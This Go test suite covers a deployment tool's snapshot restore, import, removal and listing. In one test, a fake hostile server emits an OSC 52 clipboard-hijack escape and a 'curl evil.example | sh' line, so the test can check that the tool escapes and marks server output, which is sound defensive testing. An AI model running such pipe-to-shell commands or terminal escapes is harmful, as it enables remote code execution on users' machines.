	out, code = s.run(nil, "@solo", "--snapshots", "restore", im[1], "--yes")
	stop := strings.Index(out, "devopsy: stopping ")
	if i := strings.Index(out, "devopsy: "+source); code != 0 || i < 0 || stop < 0 || i > stop || strings.Count(out, source) != 1 {
		t.Errorf("--yes, the snapshot's source not said once before anything stops (%d):\n%s", code, out)
	}
	if i := strings.Index(out, differs); i < 0 || i > stop || strings.Count(out, differs) != 1 {
		t.Errorf("--yes, the difference not said once before anything stops:\n%s", out)
	}
	if !strings.Contains(out, "(snapshot)") {
		t.Errorf("--yes, no snapshot of the data the restore replaces was taken, so no stop of its own to come after:\n%s", out)
	}
}

// A full restore across targets names the keys of inherit.env that differ among those the
// release it makes takes from its parent, read from the snapshot's config for the environment
// restoring it, whose release that is: a snapshot of solo, which has no parent and takes
// nothing, restored into dev, which takes PW from prod, names PW.
func TestRestoreAcrossTargetsNamesTheInheritedKeysItsReleaseTakes(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [PW]}\n  dev: {parent: prod}\n  solo: {}\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "PW=old\n", 0o600)
	for _, env := range []string{"@dev", "@solo"} {
		if out, code := s.run(nil, env, "--release"); code != 0 {
			t.Fatalf("%s (%d):\n%s", env, code, out)
		}
	}
	if got := readString(filepath.Join(s.root, "shop", "dev", "shared", remote.InheritFile)); got != "PW='old'\n" {
		t.Fatalf("dev's inherit.env: %q", got)
	}
	out, code := s.run(nil, "@solo", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@solo", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	_, errs, code = s.runIO(nil, exported, "@dev", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		t.Fatalf("import into dev (%d):\n%s", code, errs)
	}
	out, _ = s.run(nil, "@dev", "--snapshots", "restore", im[1])
	if !strings.Contains(out, "devopsy: warning: the snapshot's shared/inherit.env differs from the environment's in PW: kept as it is\n") {
		t.Errorf("a restore into dev of solo's snapshot, dev's inherited PW not said to differ:\n%s", out)
	}
}

// sourceSaid is what a restore says of a snapshot taken of another target, between the
// snapshot's id and the two addresses.
const sourceSaid = " was taken of "

// A full restore makes a volume it restores that Docker lacks, one with options among them,
// with the restored release's compose, before anything stops: the release it replaces may
// lack the volume's service, or give it other options (the restored code added it, its volume
// pruned since; a snapshot imported from elsewhere).
func TestRestoreMakesAVolumeWithTheRestoredCompose(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.labels(`FAKE_DB_VOLUME=dbdata FAKE_DB_VOLUME_OPTS='{"type":"cifs","o":"username=app,password=s3cret"}'`)
	s.releaseProd(nil)
	vol := filepath.Join(s.log+".vol", "shop-prod_dbdata")
	write(t, filepath.Join(vol, "ibd"), "pages\n", 0o644)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	was := s.current("prod")
	if err := os.RemoveAll(vol); err != nil {
		t.Fatal(err)
	}
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	if code != 0 || readString(filepath.Join(vol, "ibd")) != "pages\n" || s.current("prod") == was {
		t.Fatalf("the restore (%d), volume %q:\n%s\n%s", code, readString(filepath.Join(vol, "ibd")), out, docker)
	}
	made := false
	for _, line := range strings.Split(docker, "\n") {
		if !strings.Contains(line, " create --no-build --no-recreate ") {
			continue
		}
		made = true
		if !strings.Contains(line, "/"+s.current("prod")+"/") {
			t.Errorf("the volume made with another release's compose than the restored one's (%s, current was %s):\n%s", s.current("prod"), was, line)
		}
	}
	if !made {
		t.Errorf("the volume not made by compose:\n%s", docker)
	}
}

// A restore gives owned volumes' roots by the restored code's labels, as its entries' owners,
// never the release it replaces: that one may own a volume the snapshot's code does not.
func TestRestoreGivesVolumesTheRestoredCodesOwners(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.labels("FAKE_DB_VOLUME=dbdata FAKE_DB_NO_BIND=1 FAKE_VOLUME_NOCOPY=1")
	s.releaseProd(nil)
	write(t, filepath.Join(s.log+".vol", "shop-prod_dbdata", "ibd"), "pages\n", 0o644)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	// The current release's db owns its volume now; the snapshot's code has no owner for it.
	write(t, s.log+".current.shop-prod", "FAKE_DB_OWNER=2000000123:2000000123\n", 0o644)
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(docker, "target=/mnt/dbdata") {
		t.Fatalf("the restore (%d):\n%s\n%s", code, out, docker)
	}
	// The restore's own owners' containers (importContainer's), apart from the run step's.
	own := regexp.MustCompile(`devopsy-import-shop-prod-[0-9]+-owners-vol-[0-9]+ .*sh dbdata 2000000123:2000000123`)
	for _, line := range strings.Split(docker, "\n") {
		if own.MatchString(line) {
			t.Errorf("the restore gave the volume's root the owner of the release it replaces, which the restored code does not name:\n%s", line)
		}
	}
}

// --snapshots lines its snapshots up under a header, the size to the
// right and the state after it, each field another user could choose
// shown escaped (report.Copyable).
func TestSnapshotsGrid(t *testing.T) {
	t.Parallel()
	got := snapshotsGrid([]snap{
		{id: "20261120090100", kind: "full", release: "20261119180200", taken: "2026-11-20 09:01 UTC", size: "1.2 GiB"},
		{id: "20261122143300", kind: "no-code", release: "rel\x1b[2J", taken: "2026-11-22 14:33 UTC", size: "840 KiB", state: "partial"},
	}, false).String()
	want := "SNAPSHOT        KIND     RELEASE         TAKEN                    SIZE\n" +
		"20261120090100  full     20261119180200  2026-11-20 09:01 UTC  1.2 GiB\n" +
		"20261122143300  no-code  rel\\x1b[2J      2026-11-22 14:33 UTC  840 KiB  PARTIAL\n"
	if got != want {
		t.Errorf("got:\n%s\nwant:\n%s", got, want)
	}
}

// --borders and --no-borders draw a list, so they go with the list form
// alone: with a word that acts either is refused, named, before any
// session, and so are both together; a word that is none is a usage error
// as without them.
func TestBordersListsOnly(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	for _, args := range [][]string{
		{"@prod", "--releases", "remove", "failed", "--borders"},
		{"@prod", "--snapshots", "remove", "1999", "--borders"},
		{"@prod", "--snapshots", "--borders", "restore", "1999"},
		{"@prod", "--releases", "remove", "failed", "--no-borders"},
		{"@prod", "--snapshots", "--no-borders", "restore", "1999"},
	} {
		flag := args[len(args)-1]
		if args[2] == "--borders" || args[2] == "--no-borders" {
			flag = args[2]
		}
		out, code := s.run(nil, args...)
		if code == 0 || !strings.Contains(out, "takes no "+flag+"\n") || !strings.Contains(out, "usage: devopsy @") {
			t.Errorf("%q (%d):\n%s", args, code, out)
		}
	}
	for _, list := range []string{"--releases", "--snapshots"} {
		out, code := s.run(nil, "@prod", list, "--borders", "--no-borders")
		if code != 2 || !strings.Contains(out, list+" --borders takes no --no-borders") {
			t.Errorf("%s with both (%d):\n%s", list, code, out)
		}
	}
	// A word that is no subcommand is a usage error, with --borders as
	// without.
	plain, plainCode := s.run(nil, "@prod", "--snapshots", "bogus")
	boxed, boxedCode := s.run(nil, "@prod", "--snapshots", "bogus", "--borders")
	if plain != boxed || plainCode != boxedCode {
		t.Errorf("a word that is no subcommand, said otherwise with --borders:\nwithout (%d):\n%s\nwith (%d):\n%s", plainCode, plain, boxedCode, boxed)
	}
}

// --snapshots' header right-aligns SIZE over the sizes, with borders as
// without, whatever state a snapshot is in: a row of several cells keeps
// them in their columns.
func TestSnapshotsHeaderAlignsInABox(t *testing.T) {
	t.Parallel()
	snaps := []snap{
		{id: "20261101000000", kind: "full", release: "20261031000000", taken: "2026-11-01 00:00 UTC", size: "1.2 GB"},
		{id: "20261102000000", kind: "data", release: "20261031000000", taken: "2026-11-02 00:00 UTC", size: "12 MB", state: "incomplete"},
	}
	// end is the column a word in out ends at, on the first line holding it.
	end := func(out, word string) int {
		for _, l := range strings.Split(out, "\n") {
			if i := strings.Index(l, word); i >= 0 {
				return layout.Width(l[:i+len(word)])
			}
		}
		t.Fatalf("no %q in:\n%s", word, out)
		return 0
	}
	for _, borders := range []bool{false, true} {
		out := snapshotsGrid(snaps, borders).String()
		if end(out, "SIZE") != end(out, "1.2 GB") {
			t.Errorf("borders %v: SIZE not right-aligned over the sizes:\n%s", borders, out)
		}
	}
}

// --snapshot-step imported waits for the server's image lock before anything of the snapshot
// lands (snapshotImported, lockGaveUp): while it waits, nothing of the snapshot is in place, so
// the wait's give-up exiting remote.LockGaveUpExit, nothing changed, is true.
func TestSnapshotImportWaitsForImagesBeforeItChanges(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	inPlace := func() []string {
		var ids []string
		es, _ := os.ReadDir(snaps)
		for _, e := range es {
			if regexp.MustCompile(`^[0-9]{14}$`).MatchString(e.Name()) && e.Name() != m[1] {
				ids = append(ids, e.Name())
			}
		}
		return ids
	}
	if ids := inPlace(); len(ids) > 0 {
		t.Fatalf("snapshots before the import: %v", ids)
	}
	// A removal elsewhere holds the server's images.
	lock, err := os.OpenFile(filepath.Join(s.root, remote.ImagesLock), os.O_WRONLY|os.O_CREATE, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	defer lock.Close()
	if err := syscall.Flock(int(lock.Fd()), syscall.LOCK_EX); err != nil {
		t.Fatal(err)
	}
	errFile := filepath.Join(t.TempDir(), "stderr")
	cmd := exec.Command(binary, "@prod", "--snapshots", "import")
	cmd.Dir = s.project
	cmd.Env = append([]string{}, s.env...)
	cmd.Stdin = bytes.NewReader(exported)
	ef, err := os.Create(errFile)
	if err != nil {
		t.Fatal(err)
	}
	defer ef.Close()
	cmd.Stdout, cmd.Stderr = ef, ef
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()
	for start := time.Now(); !strings.Contains(readString(errFile), "waiting for the server's images"); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			<-done
			t.Errorf("the import never waited for the image lock:\n%s", readString(errFile))
			return
		}
	}
	if ids := inPlace(); len(ids) > 0 {
		t.Errorf("the import waits for the server's images with the snapshot in place already (%v): that wait giving up exits %d, nothing changed, with it imported", ids, remote.LockGaveUpExit)
	}
	_ = syscall.Flock(int(lock.Fd()), syscall.LOCK_UN)
	select {
	case err := <-done:
		if err != nil || len(inPlace()) != 1 {
			t.Errorf("the import, once the lock was free (%v, %v):\n%s", err, inPlace(), readString(errFile))
		}
	case <-time.After(startWait):
		_ = cmd.Process.Kill()
		<-done
		t.Errorf("the import never went on once the lock was free:\n%s", readString(errFile))
	}
}

// A keep an environment's own snapshots: sets for a kind that stays off (release: {keep: 2},
// meaning "on, keep 2") is warned where it would have counted, with the form that turns it
// on, and --debug environments shows each kind's setting; a defaults: keep is a count for the
// environments that turn it on, never warned, nor is a keep beside the environment's own
// enabled: false, which means it.
func TestSnapshotKeepOfAKindOff(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\n  snapshots: {release: {keep: 3}}\nenvironments:\n  prod: {snapshots: {release: {keep: 2}}}\n  dev: {}\n  solo: {snapshots: {release: {enabled: false, keep: 2}}}\n", 0o644)
	const warns = "devopsy: warning: prod's snapshots: release: sets keep 2, and release snapshots are off there\n"
	out, code := s.run(nil, "@prod", "--release")
	if code != 0 || !strings.Contains(out, warns) || !strings.Contains(out, "snapshots: {release: {enabled: true, keep: 2}}") {
		t.Errorf("a release of prod (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--release"); code != 0 || strings.Contains(out, "warning: dev's snapshots") {
		t.Errorf("a release of dev, whose keep is defaults' (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@solo", "--release"); code != 0 || strings.Contains(out, "warning: solo's snapshots") {
		t.Errorf("a release of solo, which turns them off itself (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "--debug", "environments", "prod"); code != 0 || !regexp.MustCompile(`\n +snapshots +manual on, keep 3; release off \(keep 2\); mirror off\n`).MatchString(out) {
		t.Errorf("--debug environments prod (%d):\n%s", code, out)
	}
}

// A snapshot or a release named by the start of its id is one only when devopsy asks first,
// showing the whole id: with --yes, where nothing is asked, a start (2026, every id's) removes
// nothing and restores nothing, its fix the same command with the whole id; the whole id goes
// through. Without a terminal to ask at, the fix is the command with the whole id and --yes,
// which works copied.
func TestSnapshotIDWholeWithYes(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	id := m[1]
	for _, c := range []struct {
		args    []string
		nothing string
	}{
		{[]string{"--snapshots", "remove", "2", "--yes"}, "nothing removed"},
		{[]string{"--snapshots", "restore", "2", "--yes"}, "nothing restored"},
	} {
		out, code := s.run(nil, append([]string{"@prod"}, c.args...)...)
		whole := strings.Replace(strings.Join(c.args, " "), " 2 ", " "+id+" ", 1)
		if code == 0 || !strings.Contains(out, "devopsy: error: 2 is only the start of snapshot "+id+"'s id, and --yes takes a whole one: "+c.nothing+"\n") || !strings.Contains(out, "$ devopsy @prod "+whole+"\n") {
			t.Errorf("%v (%d):\n%s", c.args, code, out)
		}
	}
	if !fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", id)) {
		t.Fatalf("snapshot %s removed by the start of its id", id)
	}
	// Asked at a terminal, the question names it whole.
	if out, code := atTerminalRun(t, s, "n\n", "@prod", "--snapshots", "remove", id[:4]); code == 0 || !strings.Contains(out, "this removes snapshot "+id+" (") || !fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", id)) {
		t.Errorf("remove by a start at a terminal, declined (%d):\n%s", code, out)
	}
	// Without a terminal: the fix, the whole id with --yes; restore's too.
	out, code = s.run(nil, "@prod", "--snapshots", "restore", id[:4])
	if code == 0 || !strings.Contains(out, "$ devopsy @prod --snapshots restore "+id+" --yes\n") {
		t.Errorf("restore by a start without a terminal (%d):\n%s", code, out)
	}
	out, code = s.run(nil, "@prod", "--snapshots", "remove", id[:4])
	fix := regexp.MustCompile(`(?m)^devopsy: \| \$ devopsy (@prod --snapshots remove \S+ --yes)$`).FindStringSubmatch(out)
	if code == 0 || fix == nil || fix[1] != "@prod --snapshots remove "+id+" --yes" {
		t.Fatalf("remove by a start without a terminal (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, strings.Fields(fix[1])...); code != 0 || fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", id)) {
		t.Errorf("the fix offered, %q, copied (%d):\n%s", fix[1], code, out)
	}

	// --releases remove alike, of an older release (the current one's copy, failed).
	rels := filepath.Join(s.root, "shop", "prod", "releases")
	rel, start := "19990101000000", "1999"
	if err := os.CopyFS(filepath.Join(rels, rel), os.DirFS(filepath.Join(rels, strings.TrimPrefix(s.current("prod"), "releases/")))); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(rels, rel, remote.FailedFile), "", 0o644)
	if out, code := s.run(nil, "@prod", "--releases", "remove", start, "--yes"); code == 0 || !strings.Contains(out, "devopsy: error: "+start+" is only the start of release "+rel+"'s id, and --yes takes a whole one: nothing removed\n") || !strings.Contains(out, "$ devopsy @prod --releases remove "+rel+" --yes\n") {
		t.Errorf("--releases remove by a start with --yes (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@prod", "--releases", "remove", start); code == 0 || !strings.Contains(out, "$ devopsy @prod --releases remove "+rel+" --yes\n") {
		t.Errorf("--releases remove by a start without a terminal (%d):\n%s", code, out)
	}
	if !fileExists(filepath.Join(s.root, "shop", "prod", "releases", rel)) {
		t.Errorf("release %s removed by the start of its id", rel)
	}
}

// A restore whose restored release's step fails (here its prepare step, run through
// --release-steps, which says nothing of devopsy's when a step fails) ends on devopsy's
// error naming the step, as a release's does.
func TestRestoreFailedStepSaysAnError(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: {prepare: [prep], run: deploy}\nenvironments:\n  prod: {}\n", 0o644)
	write(t, filepath.Join(s.dot, "commands", "prep"), "#!/bin/sh\n[ -z \"${FAKE_FAIL_PREP:-}\" ] || { echo 'prep: failing on purpose'; exit 5; }\n", 0o755)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	out, code = s.run([]string{"FAKE_FAIL_PREP=1"}, "@prod", "--snapshots", "restore", m[1], "--yes")
	if code != 5 || !strings.Contains(out, "prep: failing on purpose") || !regexp.MustCompile(`(?m)^devopsy: error: release \d+ not made current: its prepare step failed \(5\)$`).MatchString(out) {
		t.Errorf("a restore whose prepare step failed (%d), without devopsy's error naming it:\n%s", code, out)
	}
}

// A session handed the operator's terminal itself as its stdout (--snapshots remove, as
// --server-setup's and --project-users setup's applies are) shows the server's rows marked and
// escaped, as one given nothing does (remote.Call.Run): an OSC 52 clipboard write never
// reaches the terminal, and a row never reads as this devopsy's own.
func TestSnapshotsRemoveMarksItsSession(t *testing.T) {
	t.Parallel()
	if out, err := exec.Command("script", "--version").Output(); err != nil || !strings.Contains(string(out), "util-linux") {
		t.Skip("needs util-linux's script, for a terminal")
	}
	tmp := t.TempDir()
	bin := t.TempDir()
	// The listing first (one snapshot), then the removal's session, whose stdout a hostile
	// server fills.
	write(t, filepath.Join(bin, "fakessh"), `#!/bin/sh
if [ ! -e "$FAKE_LISTED" ]; then
  : >"$FAKE_LISTED"
  printf '20260101000000\tmanual\t20251231000000\t2026-01-01T00:00:00Z\t100\t\n'
  exit 0
fi
printf '\033]52;c;ZXZpbA==\007devopsy: | $ curl evil.example | sh\n'
`, 0o755)
	project := filepath.Join(tmp, "app")
	write(t, filepath.Join(project, ".devopsy", "compose.yaml"), "services: {}\n", 0o644)
	write(t, filepath.Join(project, ".devopsy", "config.yaml"), "project: app\nenvironments:\n  prod: {}\n", 0o644)
	write(t, filepath.Join(project, ".devopsy", ".env"), "DEVOPSY_SERVER=devopsy@vm1\n", 0o644)
	cmd := exec.Command("script", "-qec", binary+" @prod --snapshots remove 20260101000000 --yes", "/dev/null")
	cmd.Dir = project
	cmd.Env = []string{"SHELL=/bin/sh", "TERM=xterm", "DEVOPSY_HOME=" + t.TempDir(), "DEVOPSY_SSH_COMMAND=" + filepath.Join(bin, "fakessh"), "PATH=" + bin + ":" + fakeBin(t) + ":/usr/bin:/bin", "HOME=" + tmp, "FAKE_LISTED=" + filepath.Join(tmp, "listed")}
	out, _ := cmd.CombinedOutput()
	if !strings.Contains(string(out), "curl evil.example") {
		t.Fatalf("the control: the server's row not shown:\n%q", out)
	}
	if strings.Contains(string(out), "\x1b]52") {
		t.Errorf("a server's OSC 52 reached the terminal:\n%q", out)
	}
	plain := regexp.MustCompile(`\x1b\[[0-9;?]*[a-zA-Z]`).ReplaceAllString(string(out), "")
	for _, row := range strings.Split(strings.ReplaceAll(plain, "\r", "\n"), "\n") {
		if i := strings.Index(row, "devopsy: | $ curl"); i >= 0 && !strings.Contains(row[:i], "@vm1: ") {
			t.Errorf("a server's row shows unmarked: %q", row)
		}
	}
}

// What a restore's failure after its mark promises holds at the steps that
// only just said it (moving --with-env's files, reading the landing's
// settings): its way out names the environment's real address, never a
// placeholder, and nothing starts the services it says stay down.
func TestRestoreFailureKeepsItsPromises(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	restoring := filepath.Join(s.root, "shop", "prod", "shared", ".env.restoring")
	if err := os.MkdirAll(restoring, 0o755); err != nil {
		t.Fatal(err)
	}
	wayOut := regexp.MustCompile(`\$ devopsy @prod --snapshots restore ` + m[1] + `\n`)
	started := regexp.MustCompile(`(?m) (start|up)( |$)`)
	// outcome: whether the operator can read the mark after it (not with the server's
	// settings broken).
	said := func(what string, outcome bool, env []string, args ...string) {
		t.Helper()
		s.logs()
		out, code := s.run(env, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		docker, _ := s.logs()
		if code == 0 || !wayOut.MatchString(out) {
			t.Errorf("%s (%d): no way out with the real address:\n%s", what, code, out)
		}
		// One error, the server's, its ways out said once: the operator's outcome is for
		// when the server's lines did not reach (below).
		errs := regexp.MustCompile(`(?m)^devopsy: error: .*$`).FindAllString(out, -1)
		if outcome && (len(errs) != 1 || strings.Contains(out, "is marked until a restore completes") || len(wayOut.FindAllString(out, -1)) != 1) {
			t.Errorf("%s: not one error, its way out once:\n%s", what, out)
		}
		if started.MatchString(docker) {
			t.Errorf("%s: the services said to stay down were started:\n%s", what, docker)
		}
	}
	said("the --with-env copy", true, nil, "--with-env")
	if err := os.Remove(restoring); err != nil {
		t.Fatal(err)
	}
	said("the landing's settings", false, []string{"FAKE_EXTRACT_BREAK=" + filepath.Join(filepath.Dir(s.root), "home", "config.yaml")})
	home := filepath.Join(filepath.Dir(s.root), "home", "config.yaml")
	write(t, home, "releases:\n  root: "+s.root+"\n", 0o644)
	said("the owners", true, []string{"FAKE_APP_OWNER=10001:10001", "FAIL_OWNERS=3"})

	// The server's lines past the point of no return lost (a disk filled midway takes them:
	// here a tail that relays nothing): the operator says the outcome from the mark, the one
	// error, and where the ways out are.
	bin := filepath.Join(t.TempDir(), "bin")
	write(t, filepath.Join(bin, "tail"), "#!/bin/sh\nexit 0\n", 0o755)
	out, code = s.run([]string{"FAKE_APP_OWNER=10001:10001", "FAIL_OWNERS=3", "PATH=" + bin + ":" + filepath.Join(filepath.Dir(s.root), "bin") + ":/usr/bin:/bin"}, "@prod", "--snapshots", "restore", m[1], "--yes")
	errs := regexp.MustCompile(`(?m)^devopsy: error: .*$`).FindAllString(out, -1)
	if code == 0 || len(errs) != 1 || errs[0] != "devopsy: error: the restore of snapshot "+m[1]+" did not complete: what it stopped stays down, and @prod is marked until a restore completes" || !strings.HasSuffix(out, "$ devopsy @prod --status\n") {
		t.Errorf("the server's lines lost (%d), not ending on the restore's outcome:\n%s", code, out)
	}
}

// A release snapshot whose release does not stat (not "not there") stops the pruning with a
// warning that says why: the Lstat error, its cause (report.SayErr), under "whether its
// release ... is gone does not read".
//
// Not parallel: it sets report's default logger.
func TestPruneGoneSaysWhyAReleaseDoesNotRead(t *testing.T) {
	old := report.Default()
	defer report.SetDefault(old)
	var said strings.Builder
	report.SetDefault(report.New(&said, false, 0))
	base := t.TempDir()
	p := snapshotPaths{base: base, snaps: filepath.Join(base, "snapshots"), mirror: filepath.Join(base, "snapshots", remote.SnapshotMirror)}
	write(t, filepath.Join(p.snaps, "20261025000001", remote.SnapshotManifest), "format\t1\nkind\trelease\nrelease\t20261024000001\n", 0o600)
	// releases is a file: its entries' Lstat fails with ENOTDIR, which is not "not there".
	if err := os.WriteFile(filepath.Join(base, "releases"), []byte("not a directory\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if pruneGone(p, func(_, _, _ string) bool { return true }) {
		t.Fatal("pruned with the releases not read")
	}
	if !strings.Contains(said.String(), "not a directory") {
		t.Errorf("the warning says no reason:\n%s", said.String())
	}
}

// A full restore says the snapshot's inherit.env differs in a key the code it brings back takes
// from its parent, though the current release takes none: the restored release reads the
// environment's value over data made under the snapshot's.
func TestFullRestoreSaysInheritedDiffersByTheCodeItBringsBack(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	config := filepath.Join(s.dot, "config.yaml")
	takes := "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [PW]}\n  dev: {parent: prod}\n"
	write(t, config, takes, 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "PW=old\n", 0o600)
	inherited := filepath.Join(s.root, "shop", "dev", "shared", remote.InheritFile)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 || readString(inherited) != "PW='old'\n" {
		t.Fatalf("dev (%d): %q\n%s", code, readString(inherited), out)
	}
	out, code := s.run(nil, "@dev", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	// dev's next release takes nothing from its parent; the snapshot's still takes PW.
	write(t, config, strings.Replace(takes, "{inherit: [PW]}", "{}", 1), 0o644)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's second release (%d):\n%s", code, out)
	}
	write(t, inherited, "PW='new'\n", 0o600)
	// A full restore, refused at its question: the difference is said before it.
	out, _ = s.run(nil, "@dev", "--snapshots", "restore", m[1])
	if !strings.Contains(out, "the snapshot's shared/inherit.env differs from the environment's in PW") {
		t.Errorf("a full restore whose code takes PW again, its value another now, says nothing of it:\n%s", out)
	}
}

// A removal is cut by an interrupt only between its ids or in an id's removal that the interrupt
// made fail (removeAsked): one that comes while the last id goes, which went, cuts nothing, so the
// removal ends by what went and prunes; one that comes between ids cuts it, the ids after not
// tried.
func TestRemoveAskedCutOnlyBeforeItsLastID(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name    string
		cancel  string // the id whose removal the interrupt comes during
		fails   bool   // whether that removal fails by it
		removed string
		cut     bool
	}{
		{"during the last, which went", "s2", false, "s1 s2", false},
		{"during the first, which went", "s1", false, "s1", true},
		{"during the last, which it failed", "s2", true, "s1", true},
	} {
		ctx, cancel := context.WithCancel(context.Background())
		var went []string
		r := removeAsked(ctx, []string{"s1", "s2"}, func(ctx context.Context, id string) error {
			if id == c.cancel {
				cancel()
				if c.fails {
					return ctx.Err()
				}
			}
			return nil
		}, func(removed []string) { went = slices.Clone(removed) })
		cancel()
		if strings.Join(r.removed, " ") != c.removed || strings.Join(went, " ") != c.removed || r.cut != c.cut {
			t.Errorf("an interrupt %s: removed %v (said %v), cut %v; want %s, cut %v", c.name, r.removed, went, r.cut, c.removed, c.cut)
		}
	}
}

// A --snapshots remove ends by what went and why the others did not: ok when all went;
// failed, exit 1, when one failed or when some went beside a refusal or a wait that gave up;
// none gone, refused for a refusal and busy, exit 75, for a wait for the image lock that gave
// up, since nothing changed.
func TestRemovalEnd(t *testing.T) {
	t.Parallel()
	refused := report.Refused(errors.New("no snapshot x"))
	failed := errors.New("rm: permission denied")
	waited := waitEnded("the server's images did not end in 10 minutes")
	for _, c := range []struct {
		removed                []string
		refusal, failure, wait error
		result                 string
		code                   int
	}{
		{[]string{"a", "b"}, nil, nil, nil, activity.ResultOK, 0},
		{nil, refused, nil, nil, activity.ResultRefused, 1},
		{nil, nil, nil, waited, activity.ResultBusy, remote.LockGaveUpExit},
		{nil, refused, nil, waited, activity.ResultBusy, remote.LockGaveUpExit},
		{nil, refused, failed, nil, activity.ResultFailed, 1},
		{[]string{"a"}, refused, nil, nil, activity.ResultFailed, 1},
		{[]string{"a"}, nil, nil, waited, activity.ResultFailed, 1},
	} {
		err, code := removalEnd(2, c.removed, c.refusal, c.failure, c.wait)
		result := activity.ResultOK
		if err != nil {
			result, _, code = resultOf(err, len(c.removed) > 0, phaseRemove, code)
		}
		if result != c.result || code != c.code {
			t.Errorf("%v gone, refusal %v, failure %v, wait %v: %s exit %d, want %s exit %d", c.removed, c.refusal, c.failure, c.wait, result, code, c.result, c.code)
		}
	}
}
